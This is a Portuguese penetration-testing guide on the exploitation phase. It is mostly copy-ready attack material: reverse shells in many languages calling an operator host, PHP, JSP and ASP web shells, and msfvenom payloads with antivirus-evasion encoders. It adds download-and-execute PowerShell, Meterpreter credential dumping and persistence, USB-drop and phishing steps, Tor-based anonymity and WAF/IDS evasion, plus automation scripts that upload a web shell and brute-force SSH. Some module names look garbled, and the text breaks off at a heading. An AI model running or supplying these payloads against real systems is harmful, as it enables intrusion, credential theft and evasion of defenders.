# Fase 4 - Exploração

## O que é
A exploração é a fase de **tentativa de exploração das vulnerabilidades** identificadas na fase anterior. É onde se tenta obter acesso não autorizado ao sistema alvo.

---

## Objetivos Principais
- **Confirmar vulnerabilidades** através de exploração real
- **Obter acesso** ao sistema alvo
- **Executar código** arbitrário
- **Escapar de sandboxes** quando aplicável
- **Demonstrar impacto** real das vulnerabilidades
- **Coletar evidências** para o relatório

---

## Diferença entre Avaliação de Vulnerabilidades e Exploração

| Aspecto | Avaliação de Vulnerabilidades | Exploração |
|---------|------------------------------|------------|
| **Foco** | Identificar falhas | Explorar falhas |
| **Método** | Scanning | Exploitation |
| **Risco** | Alto | Muito Alto |
| **Resultado** | Lista de vulnerabilidades | Acesso ao sistema |
| **Objetivo** | Descobrir | Comprometer |

---

## O que fazer (Checklist)

### Preparação
- Revisar vulnerabilidades encontradas
- Selecionar ferramentas de exploração
- Configurar ambiente de teste
- Preparar payloads
- Configurar listeners

### Exploração
- Testar exploits em cada vulnerabilidade
- Tentar reverse shells
- Tentar web shells
- Explorar configurações incorretas
- Explorar credenciais fracas

### Pós-Exploração (início)
- Verificar tipo de acesso obtido
- Verificar permissões
- Verificar persistência
- Coletar informações iniciais

---

## Ferramentas Populares Detalhadas

| Ferramenta | Tipo | Descrição | Uso Principal |
|------------|------|-----------|---------------|
| **Metasploit** | CLI | Framework de exploração completo | Exploitation framework |
| **Netcat** | CLI | Ferramenta de rede versátil | Reverse shells |
| **Socat** | CLI | Netcat avançado | Reverse shells avançados |
| **Curl** | CLI | Cliente HTTP | Web exploitation |
| **Wget** | CLI | Download de arquivos | Download de payloads |
| **Python** | CLI | Linguagem de script | Payloads e exploits |
| **PHP** | CLI | Linguagem de script | Web shells |
| **Bash** | CLI | Shell | Reverse shells |
| **PowerShell** | CLI | Shell Windows | Windows exploitation |
| **Curl** | CLI | Cliente HTTP | API testing |
| **Gobuster** | CLI | Directory brute force | Web enumeration |
| **Hydra** | CLI | Brute force | Credential testing |
| **John the Ripper** | CLI | Password cracking | Hash cracking |
| **Hashcat** | CLI | GPU password cracking | Hash cracking |
| **SQLMap** | CLI | SQL injection | Database exploitation |
| **XSStrike** | CLI | XSS scanner | XSS exploitation |
| **Commix** | CLI | Command injection | OS command injection |
| **Wfuzz** | CLI | Web fuzzer | Parameter fuzzing |
| **ffuf** | CLI | Web fuzzer | Directory fuzzing |

---

## Ferramentas do Kali Linux

### **metasploit** - Framework de Exploração
```bash
# Iniciar Metasploit
msfconsole

# Buscar exploits
search type:exploit platform:windows

# Usar exploit
use exploit/windows/smb/ms17_010_eternalblue

# Configurar opções
set RHOSTS target.com
set LHOST 192.168.1.100
set LPORT 4444

# Executar exploit
exploit

# Meterpreter
sysinfo
getuid
hashdump
```

### **netcat** - Reverse Shell
```bash
# Listener
nc -lvnp 4444

# Reverse Shell (Bash)
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1

# Reverse Shell (Python)
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.100",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Reverse Shell (PHP)
php -r '$sock=fsockopen("192.168.1.100",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Reverse Shell (Perl)
perl -e 'use Socket;$i="192.168.1.100";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Bind Shell
nc -lvnp 4444 -e /bin/sh
```

### **socat** - Reverse Shell Avançado
```bash
# Listener
socat TCP-LISTEN:4444,reuseaddr FILE:`tty`,raw,echo=0

# Reverse Shell (TTY)
socat TCP:192.168.1.100:4444 EXEC:/bin/sh,pty,stderr,setsid,sigint,sane

# Reverse Shell (Windows)
socat TCP:192.168.1.100:4444 EXEC:'cmd.exe',pipes

# Reverse Shell (criptografado)
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -out shell.crt
openssl s_server -accept 4444 -cert shell.crt -key shell.key
```

### **curl** - Web Exploitation
```bash
# Download de payload
curl -o payload.exe http://target.com/payload.exe

# Upload de arquivo
curl -X POST -F "file=@shell.php" http://target.com/upload

# Testar Command Injection
curl "http://target.com/page?cmd=id"

# Testar SSRF
curl "http://target.com/page?url=http://169.254.169.254"

# Testar File Inclusion
curl "http://target.com/page?file=../../../../etc/passwd"
```

### **python** - Payloads e Exploits
```bash
# Reverse Shell
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.100",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Web Server para payloads
python -m http.server 80

# Simple HTTP Server com autenticação
python -c "import BaseHTTPServer,SimpleHTTPServer;SimpleHTTPServer.test()"
```

### **php** - Web Shells
```bash
# Web Shell básica
<?php echo system($_GET['cmd']); ?>

# Web Shell com upload
<?php
if(isset($_FILES['file'])){
    move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
    echo "Upload complete";
}
?>

# Reverse Shell PHP
<?php
$sock=fsockopen("192.168.1.100",4444);
exec("/bin/sh -i <&3 >&3 2>&3");
?>
```

### **powershell** - Windows Exploitation
```bash
# Download e execução
powershell -c "Invoke-WebRequest -Uri http://target.com/payload.exe -OutFile payload.exe; .\payload.exe"

# Reverse Shell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('192.168.1.100',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Meterpreter
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.100/Invoke-MetasploitPayload.ps1')"
```

### **commix** - Command Injection
```bash
# Scan básico
commix -u "http://target.com/page?cmd=id"

# Com autenticação
commix -u "http://target.com/page?cmd=id" --cookie="session=abc123"

# Shell
commix -u "http://target.com/page?cmd=id" --os-cmd="id"

# Web shell
commix -u "http://target.com/page?cmd=id" --web-shell
```

### **sqlmap** - SQL Injection Exploitation
```bash
# Shell
sqlmap -u "http://target.com/page?id=1" --os-shell

# Web shell
sqlmap -u "http://target.com/page?id=1" --os-pwn

# Dump de banco de dados
sqlmap -u "http://target.com/page?id=1" --dump-all

# Bypass de WAF
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment --random-agent
```

---

## Tipos de Shells

### Reverse Shells
```bash
# Bash
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.1.100",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Perl
perl -e 'use Socket;$i="192.168.1.100";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Ruby
ruby -rsocket -e'f=TCPSocket.open("192.168.1.100",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# PHP
php -r '$sock=fsockopen("192.168.1.100",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Netcat
nc -e /bin/sh 192.168.1.100 4444

# Socat
socat TCP:192.168.1.100:4444 EXEC:/bin/sh,pty,stderr,setsid,sigint,sane
```

### Bind Shells
```bash
# Netcat
nc -lvnp 4444 -e /bin/sh

# Socat
socat TCP-LISTEN:4444,reuseaddr FILE:`tty`,raw,echo=0

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("0.0.0.0",4444));s.listen(1);conn,addr=s.accept();os.dup2(conn.fileno(),0);os.dup2(conn.fileno(),1);os.dup2(conn.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### Web Shells
```bash
# PHP
<?php echo system($_GET['cmd']); ?>

# PHP Reverse Shell
<?php $sock=fsockopen("192.168.1.100",4444);exec("/bin/sh -i <&3 >&3 2>&3");?>

# JSP
<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>

# ASP
<% Set objShell = CreateObject("WScript.Shell") %>
<% objShell.Run request("cmd") %>
```

---

## Payloads Comuns

### Windows
```bash
# Meterpreter
windows/meterpreter/reverse_tcp
windows/meterpreter/reverse_http
windows/meterpreter/reverse_https

# Shell
windows/shell/reverse_tcp
windows/shell/reverse_http

# Executável
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe > payload.exe
```

### Linux
```bash
# Meterpreter
linux/x86/meterpreter/reverse_tcp
linux/x64/meterpreter/reverse_tcp

# Shell
linux/x86/shell/reverse_tcp
linux/x64/shell/reverse_tcp

# Executável
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf > payload.elf
```

### Web
```bash
# PHP
php/meterpreter/reverse_tcp
php/reverse_php

# JSP
java/jsp_shell_reverse_tcp

# ASP
windows/meterpreter/reverse_tcp
```

---

## Técnicas de Exploração

### Exploração de Web
```bash
# SQL Injection
sqlmap -u "http://target.com/page?id=1" --os-shell

# XSS
xssstrike -u "http://target.com/page?q=test"

# Command Injection
commix -u "http://target.com/page?cmd=id"

# File Inclusion
curl "http://target.com/page?file=../../../../etc/passwd"

# Upload de web shell
curl -X POST -F "file=@shell.php" http://target.com/upload
```

### Exploração de Rede
```bash
# SMB
smbclient //target.com/share -U user%password

# SSH
ssh user@target.com

# FTP
ftp target.com

# RDP
rdesktop target.com
```

### Exploração de Sistema
```bash
# Escalação de privilégios
sudo -l
find / -perm -4000 2>/dev/null
cat /etc/passwd

# Windows
whoami /priv
net user
net localgroup administrators
```

---

## Proxy/VPN/Tor - Anonimato

### VPN (Recomendado)
```bash
# Configurar VPN antes de iniciar exploração
# Opções: NordVPN, ExpressVPN, Mullvad, ProtonVPN

# Verificar IP externo
curl ifconfig.me
curl icanhazip.com
```

### Tor
```bash
# Instalar Tor
sudo apt install tor

# Iniciar Tor
sudo service tor start

# Usar com Proxychains
proxychains msfconsole
proxychains sqlmap -u "http://target.com/page?id=1"
proxychains hydra -l admin -P wordlist.txt target.com ssh
```

### Proxychains
```bash
# Configurar /etc/proxychains4.conf
# Adicionar: socks5 127.0.0.1 9050

# Usar com qualquer ferramenta
proxychains curl http://target.com
proxychains nmap -sV target.com
proxychains ssh user@target.com
```

---

## Rate Limiting e Evasão

### Controle de Taxa
```bash
# nmap com delay entre pacotes
nmap -sV --max-rate 10 target.com

# hydra com timeout
hydra -l admin -P wordlist.txt target.com ssh -W 10

# sqlmap com delay
sqlmap -u "http://target.com/page?id=1" --delay=5

# curl com delay
for i in $(seq 1 100); do curl http://target.com/page; sleep 1; done
```

### Evasão de WAF/IDS
```bash
# nmap com evasion
nmap -f -D RND:10 target.com
nmap --source-port 53 target.com
nmap -T0 target.com  # Timing paranoid

# sqlmap com evasion
sqlmap -u "http://target.com/page?id=1" --random-agent --tamper=space2comment

# hydra com evasion
hydra -l admin -P wordlist.txt target.com ssh -f -V

# User-Agent rotation
curl -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" http://target.com
```

### Timing Seguro
```bash
# nmap timings (0-5, onde 5 é mais rápido)
nmap -T0 target.com  # Paranoid - muito lento
nmap -T1 target.com  # Sneaky
nmap -T2 target.com  # Polite
nmap -T3 target.com  # Normal (padrão)
nmap -T4 target.com  # Aggressive
nmap -T5 target.com  # Insane - muito rápido
```

---

## Metasploit Avançado

### Módulos de Exploração
```bash
# Buscar exploits
search type:exploit platform:windows
search type:exploit platform:linux
search type:exploit name:eternalblue

# Usar exploit
use exploit/windows/smb/ms17_010_eternalblue

# Configurar opções
show options
set RHOSTS target.com
set RPORT 445
set LHOST 192.168.1.100
set LPORT 4444

# Payloads
show payloads
set payload windows/x64/meterpreter/reverse_tcp

# Executar
exploit
exploit -j  # em background
```

### Meterpreter Avançado
```bash
# Informações do sistema
sysinfo
getuid
getpid
ps

# Arquivos
pwd
ls
cd
cat
download
upload

# Rede
ipconfig
ifconfig
route
arp

# Dump de credenciais
hashdump
smart_migrate
load kiwi

# Shell
shell
execute -f cmd.exe -i

# Persistência
run persistence -U -i 10 -p 4444 -r 192.168.1.100
```

### Post-Exploitation
```bash
# Módulos de pós-exploração
use post/windows/gather/enum_applications
use post/windows/gather/enum_logged_on_users
use post/windows/gather/smart_hashdump
use post/linux/gather/enum_configs
use post/linux/gather/enum_network
use post/linux/gather/enum_system

# Executar módulo
run
```

### Handlers
```bash
# Configurar handler
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.100
set LPORT 4444
exploit -j

# Verificar sessões
sessions -l
sessions -i 1
```

### Gerar Payloads
```bash
# msfvenom
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe > payload.exe
msfvenom -p linux/x64/shell/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf > payload.elf
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw > payload.php

# Encoders
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x86/shikata_ga_nai -f exe > encoded_payload.exe

# Listar payloads
msfvenom -l payloads
msfvenom -l encoders
```

---

## Técnicas Avançadas de Exploração

### Buffer Overflow
```bash
# Identificar buffer overflow
# 1. Encontrar input vulnerável
# 2. Determinar tamanho do buffer
# 3. Controle do EIP/RIP
# 4. Encontrar bad chars
# 5. Encontrar shellcode

# Ferramentas
# - pattern_create.rb
# - pattern_offset.rb
# - msf-pattern_create
# - msf-pattern_offset

# Exemplo
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2000
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 39694539
```

### Return-Oriented Programming (ROP)
```bash
# Usar quando DEP/NX está habilitado
# Encontrar gadgets úteis
ROPgadget --binary target.exe

# Ferramentas
# - ropper
# - ROPgadget
# - rp++

# Exemplo com ropper
ropper -f target.exe --search "pop rdi"
```

### Heap Spraying
```bash
# Técnica para explorar vulnerabilidades de heap
# Usar quando ASLR está habilitado

# Metasploit
use exploit/windows/browser/ie_exerans_postinstall
set LHOST 192.168.1.100
set LPORT 4444
exploit
```

### Format String Vulnerabilities
```bash
# Identificar
# 1. Encontrar input que aceita format strings
# 2. Testar com %x, %p, %n
# 3. Explorar para leak de memória ou write

# Exemplo
echo "%x.%x.%x.%x" | nc target.com 1234
```

---

## Social Engineering

### Phishing
```bash
# GToolkit
# https://gophish.github.io/

# Setup
gophish -listen-address=0.0.0.0:3333

# Configurar campanha
# 1. Criar template de email
# 2. Criar landing page
# 3. Configurar grupo de alvos
# 4. Iniciar campanha
```

### Pretexting
```bash
# Técnica de engenharia social
# 1. Criar pretexto convincente
# 2. Estabelecer confiança
# 3. Coletar informações
# 4. Usar informações para exploração

# Exemplos:
# - Falso suporte técnico
# - Falso funcionário
# - Falso auditor
```

### Vishing
```bash
# Engenharia social por telefone
# 1. Pesquisar alvo
# 2. Criar pretexto
# 3. Ligar
# 4. Coletar informações

# Ferramentas
# - spoofcaller
# - sipy
```

### USB Drops
```bash
# Deixar USBs infectados em locais públicos
# 1. Criar payload
# 2. Copiar para USB
# 3. Deixar em local visível
# 4. Coletar resultados

# Payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f exe > payload.exe
```

---

## Exploração Wireless

### WiFi
```bash
# Aircrack-ng
airmon-ng start wlan0
airodump-ng wlan0mon
airodump-ng -c [CHANNEL] --bssid [BSSID] -w output wlan0mon
aireplay-ng -0 10 -a [BSSID] wlan0mon
aircrack-ng -w wordlist.txt output-01.cap

# Wifite
wifite

# Reaver
reaver -i wlan0mon -b [BSSID]
```

### Bluetooth
```bash
#蓝牙
bluelog
hcitool scan
sdptool browse
```

---

## Client-Side Exploitation

### Browser Exploits
```bash
# Metasploit
use exploit/windows/browser/ie_exerans_postinstall
set LHOST 192.168.1.100
set LPORT 4444
exploit

# Serve malicious page
# Victim accesses URL
# Exploit triggers
```

### Document Exploits
```bash
# Metasploit
use exploit/multi/fileformat/office_word_macro
set LHOST 192.168.1.100
set LPORT 4444
exploit

# Gerar documento malicioso
# Enviar para vítima
# Vítima abre documento
# Exploit triggers
```

### PDF Exploits
```bash
# Metasploit
use exploit/multi/fileformat/pdf_js_pie
set LHOST 192.168.1.100
set LPORT 4444
exploit

# Gerar PDF malicioso
# Enviar para vítima
# Vítima abre PDF
# Exploit triggers
```

---

## Técnicas de Evasão

### AV Evasion
```bash
# Encoders
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -e x86/shikata_ga_nai -f exe > encoded.exe

# Packers
# - UPX
# - VMProtect
# - Themida

# Custom encoders
# - Veil
# - Shellter

# Veil
veil
use 1
set LHOST 192.168.1.100
set LPORT 4444
generate
```

### IDS Evasion
```bash
# Fragmentação
nmap -f target.com

# Decooção
nmap -D RND:10 target.com

# Source port
nmap --source-port 53 target.com

# Timing
nmap -T0 target.com

# User-Agent rotation
curl -A "Mozilla/5.0" http://target.com
```

### Sandbox Evasion
```bash
# Técnicas
# 1. Verificar ambiente virtual
# 2. Adiar execução
# 3. Verificar uptime
# 4. Verificar interação do usuário

# Exemplo
# - Verificar VM
# - Verificar sandbox
# - Verificar debug
```

---

## Frameworks Alternativos

### Cobalt Strike
```bash
# Setup
# https://www.cobaltstrike.com/

# Listener
listeners
http [name] [port]

# Payload
payloads http [listener] [output]

# Beacon
beacon_sleep 60
beacon_checkin
beacon_shell
```

### Sliver
```bash
# Setup
# https://github.com/BishopFox/sliver

# Gerar implant
generate --mtls 192.168.1.100 --os windows --arch amd64

# Listener
mtls --lhost 192.168.1.100

# Sessions
sessions
use [session]
```

### Mythic
```bash
# Setup
# https://github.com/its-a-feature/Mythic

# Gerar payload
# Via interface web

# Listeners
# Via interface web

# Operations
# Via interface web
```

---

## Scripts de Automação

### Script de Exploração Completa
```bash
#!/bin/bash
# exploit.sh - Exploração automatizada

TARGET=$1
OUTPUT="exploit_$(date +%Y%m%d_%H%M%S)"

mkdir -p $OUTPUT

echo "[*] Iniciando exploração para: $TARGET"

# 1. Verificar serviços
echo "[+] Verificando serviços..."
nmap -sV -p- $TARGET -oA $OUTPUT/nmap_services 2>&1

# 2. Testar SQL Injection
echo "[+] Testando SQL Injection..."
sqlmap -u "http://$TARGET/page?id=1" --batch --os-shell --output-dir=$OUTPUT/sqlmap 2>&1

# 3. Testar Command Injection
echo "[+] Testando Command Injection..."
commix -u "http://$TARGET/page?cmd=id" --batch --output-dir=$OUTPUT/commix 2>&1

# 4. Testar File Inclusion
echo "[+] Testando File Inclusion..."
curl "http://$TARGET/page?file=../../../../etc/passwd" > $OUTPUT/file_inclusion.txt 2>&1

# 5. Testar Upload
echo "[+] Testando Upload..."
echo '<?php echo system($_GET["cmd"]); ?>' > shell.php
curl -X POST -F "file=@shell.php" http://$TARGET/upload 2>&1

# 6. Brute Force
echo "[+] Testando Brute Force..."
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET ssh -o $OUTPUT/hydra_ssh.txt 2>&1

# 7. Reverse Shell
echo "[+] Preparando Reverse Shell..."
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf > $OUTPUT/payload.elf 2>&1

echo "[*] Exploração completa! Resultados em: $OUTPUT/"
```

### Script de Web Exploitation
```bash
#!/bin/bash
# web_exploit.sh - Web exploitation automatizada

TARGET=$1
OUTPUT="web_$(date +%Y%m%d_%H%M%S)"

mkdir -p $OUTPUT

echo "[*] Iniciando web exploitation para: $TARGET"

# 1. SQL Injection
echo "[+] Testando SQL Injection..."
sqlmap -u "http://$TARGET/page?id=1" --batch --dbs --output-dir=$OUTPUT/sqlmap 2>&1

# 2. XSS
echo "[+] Testando XSS..."
xssstrike -u "http://$TARGET/page?q=test" 2>&1 | tee $OUTPUT/xss.txt

# 3. Command Injection
echo "[+] Testando Command Injection..."
commix -u "http://$TARGET/page?cmd=id" --batch 2>&1 | tee $OUTPUT/commix.txt

# 4. File Inclusion
echo "[+] Testando File Inclusion..."
curl "http://$TARGET/page?file=../../../../etc/passwd" > $OUTPUT/lfi.txt 2>&1

# 5. SSRF
echo "[+] Testando SSRF..."
curl "http://$TARGET/page?url=http://169.254.169.254/latest/meta-data/" > $OUTPUT/ssrf.txt 2>&1

# 6. XXE
echo "[+] Testando XXE..."
curl -X POST http://$TARGET/api \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>' > $OUTPUT/xxe.txt 2>&1

echo "[*] Web exploitation completa! Resultados em: $OUTPUT/"
```

---

## Template de Relatório - Exploração

### Estrutura do Relatório
```markdown
# Relatório de Exploração

## 1. Resumo Executivo
- Data: [DATA]
- Alvo: [ALVO]
- Escopo: [ESCOPO]
- Vulnerabilidades exploradas: [NÚMERO]
- Acesso obtido: [TIPO]

## 2. Vulnerabilidades Exploradas
### 2.1 [Nome da Vulnerabilidade]
- **CVE**: CVE-XXXX-XXXXX
- **Severidade**: Crítica (10.0)
- **Vulnerabilidade**: [DESCRIÇÃO]
- **Exploração**: [COMO FOI EXPLORADO]
- **Acesso Obtido**: [TIPO DE ACESSO]
- **Evidência**: [EVIDÊNCIA]
- **Impacto**: [IMPACTO]

## 3. Acessos Obtidos
### 3.1 Acesso Web
- **Tipo**: Web Shell
- **URL**: http://target.com/shell.php
- **Comando**: cmd=id
- **Output**: uid=33(www-data) gid=33(www-data) groups=33(www-data)

### 3.2 Acesso SSH
- **Tipo**: Reverse Shell
- **Comando**: ssh user@target.com
- **Output**: user@target:~$

### 3.3 Acesso de Banco de Dados
- **Tipo**: SQL Injection
- **Comando**: sqlmap -u "http://target.com/page?id=1" --os-shell
- **Output**: mysql>

## 4. Evidências
### 4.1 Screenshots
- [SCREENSHOT 1]
- [SCREENSHOT 2]

### 4.2 Logs
- [LOG 1]
- [LOG 2]

### 4.3 Capturas de Ecrã
- [SCREENSHOT 1]
- [SCREENSHOT 2]

## 5. Impacto
### 5.1 Impacto Técnico
- [IMPACTO TÉCNICO]

### 5.2 Impacto de Negócio
- [IMPACTO DE NEGÓCIO]

## 6. Recomendações
### 6.1 Imediatas
- [RECOMENDAÇÃO]

### 6.2 Curto Prazo
- [RECOMENDAÇÃO]

## 7. Anexos
- Resultados brutos
- Logs de ferramentas
- Evidências
```

---

## Considerações Legais
- **Autorização**: Sempre ter autorização formal do alvo
- **Escopo**: Respeitar os limites definidos no contrato
- **Logging**: Documentar todas as ações realizadas
- **Responsabilidade**: Não causar danos ao alvo
- **Rate Limiting**: Controlar a taxa de requisições
- **Evidências**: Manter cadeia de custódia
- **Sigilo**: Não divulgar vulnerabilidades encontradas

---

## Melhores Práticas
1. **Documentar tudo** desde o início
2. **Testar em ambiente controlado** quando possível
3. **Usar payloads seguros** em produção
4. **Manter sigilo** sobre vulnerabilidades
5. **Não causar danos** ao sistema
6. **Coletar evidências** suficientes
7. **Validar explorações** manualmente
8. **Relatar imediatamente** vulnerabilidades críticas
9. **Seguir metodologia** padrão
10. **Atualizar ferramentas** antes de usar

---

## Exemplo de Fluxo Completo

```bash
# 1. Preparação
msfconsole -q
use exploit/multi/handler
set payload linux/x86/shell/reverse_tcp
set LHOST 192.168.1.100
set LPORT 4444
exploit -j

# 2. Exploração Web
sqlmap -u "http://target.com/page?id=1" --os-shell
commix -u "http://target.com/page?cmd=id"

# 3. Exploração de Rede
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com ssh

# 4. Upload de Payload
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f elf > payload.elf
curl -X POST -F "file=@payload.elf" http://target.com/upload

# 5. Coleta de Evidências
# Screenshots, logs, outputs

# 6. Relatório
# Compilar todas as evidências em relatório final
```

---

## 12. Cloud Exploitation (AWS, Azure, GCP)

### 12.1 AWS Exploitation

#### 12.1.1 Ferramentas AWS

- **Pacu** - Framework de exploração AWS
- **Stratus Red Team** - Simulação de ataques AWS
- **CloudSploit** - Scanner de segurança
- **Prowler 4.x** - Auditoria avançada com relatórios
- **Steampipe** - Query de infraestrutura como código
- **CloudQuery** - Inventário de recursos cloud

#### 12.1.2 Técnicas AWS

```bash
# Pacu - Exploração AWS
pacu
> console_setup
> iam__enum_users_roles_policies_groups
> s3__bucket_finder
> ec2__enum

# Stratus Red Team
stratus status
stratus detonate aws.credential-access.sts-get-session-token

# Exploração S3
aws s3 cp malicious-file.txt s3://bucket-name/
aws s3 sync . s3://bucket-name/

# Exploração Lambda
aws lambda invoke --function-name function-name output.json

# Exploração EC2
aws ec2 create-access-key --user-name username
```

### 12.2 Azure Exploitation

#### 12.2.1 Ferramentas Azure

- **AADInternals** - Exploração Azure AD
- **ROADtools** - Framework de exploração
- **MicroBurst** - Auditoria e exploração
- **AzureHound** - Coletor de dados

#### 12.2.2 Técnicas Azure

```bash
# AADInternals
Install-AADInternals
Get-AADIntLoginInformation -Domain target.com
Get-AADIntResetPassword -UserPrincipalName user@target.com

# ROADtools
roadrecon auth --client-id id --client-secret secret
roadrecon gather
roadrecon gui

# Exploração de Storage
az storage blob upload --account-name account --container-name container --name file --file local-file

# Exploração de Key Vault
az keyvault secret set --vault-name vault --name secret --value value
```

### 12.3 GCP Exploitation

#### 12.3.1 Ferramentas GCP

- **GCPBucketBrute** - Enumeração e exploração
- **Metasploit** - Módulos GCP
- **Stratus Red Team** - Simulação GCP

#### 12.3.2 Técnicas GCP

```bash
# Exploração de Storage
gsutil cp file gs://bucket-name/
gsutil -m cp -r . gs://bucket-name/

# Exploração de Compute
gcloud compute instances add-metadata instance-name --metadata-from-file=startup-script=startup.sh

# Exploração de IAM
gcloud projects add-iam-policy-binding project-id --member=user:user@target.com --role=roles/editor
```

## 13. Container Exploitation (Docker, Kubernetes)

### 13.1 Docker Exploitation

#### 13.1.1 Ferramentas Docker

- **Docker Exploitation** - Técnicas de escape
- **CDK** - Container Development Kit
- **Deepce** - Enumeração de containers
- **PEASS-ng** - Privilege Escalation Awesome Scripts
- **Falcos** - Detecção de ameaças em runtime
- **Sysdig** - Monitoramento e segurança
- **Tracee** - Runtime security e forense

#### 13.1.2 Técnicas Docker

```bash
# Verificar se está em container
cat /proc/1/cgroup
ls -la /.dockerenv

# Escape de container
# Método 1: Mount do host
docker run -v /:/host -it ubuntu chroot /host

# Método 2: Exploitação de kernel
# Usar CVEs conhecidas para escape

# Método 3: Acesso a Docker socket
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host

# Método 4: Variáveis de ambiente expostas
env | grep -i password
cat /proc/1/environ
```

### 13.2 Kubernetes Exploitation

#### 13.2.1 Ferramentas Kubernetes

- **kube-hunter** - Caçador de vulnerabilidades
- **kubeletctl** - Exploração de kubelet
- **CDK** - Container Development Kit
- **PEASS-ng** - Privilege Escalation

#### 13.2.2 Técnicas Kubernetes

```bash
# Exploração de API Server
kubectl get secrets --all-namespaces
kubectl get serviceaccounts --all-namespaces

# Exploração de etcd
etcdctl get / --prefix --keys-only

# Exploração de kubelet
kubeletctl scan -i node-ip

# Exploração de pods
kubectl exec -it pod-name -- /bin/sh
kubectl port-forward pod-name 8080:80

# Escala de privilégios
kubectl create rolebinding my-binding --clusterrole=admin --user=my-user --namespace=default
```

## 14. Mobile Exploitation (iOS/Android)

### 14.1 Android Exploitation

#### 14.1.1 Ferramentas Android

- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **Drozer** - Framework de testes
- **MSFVenom** - Geração de payloads

#### 14.1.2 Técnicas Android

```bash
# Frida - Hook de funções
frida -U -l hook.js com.package.name

# Frida - Bypass de root detection
frida -U -l root_bypass.js com.package.name

# Frida - Bypass de SSL pinning
frida -U -l ssl_bypass.js com.package.name

# Objection - Exploração
objection -g com.package.name explore
> android hooking list activities
> android hooking list classes
> android hooking watch class com.package.name.MainActivity

# Drozer - Exploração
drozer console connect
> run app.package.info -a com.package.name
> run app.package.attacksurface com.package.name
> run app.activity.start --component com.package.name com.package.name.MainActivity
```

### 14.2 iOS Exploitation

#### 14.2.1 Ferramentas iOS

- **Frida** - Instrumentação dinâmica
- **r2frida** - Bridge entre Radare2 e Frida
- **Objection** - Framework de exploração com comandos prontos
- **keychain-dumper** - Extração de keychain
- **Flexdecrypt** - Descriptografia

#### 14.2.2 Técnicas iOS

```bash
# Frida - Hook de funções
frida -U -l hook.js com.package.name

# Frida - Bypass de jailbreak detection
frida -U -l jailbreak_bypass.js com.package.name

# Frida - Bypass de SSL pinning
frida -U -l ssl_bypass.js com.package.name

# Objection - Exploração
objection -g com.package.name explore
> ios hooking list classes
> ios hooking watch class ClassName

# keychain-dumper
keychain-dumper -a
keychain-dumper -p com.package.name
```

---

## 15. Métricas de Sucesso da Exploração

### 15.1 Métricas Quantitativas

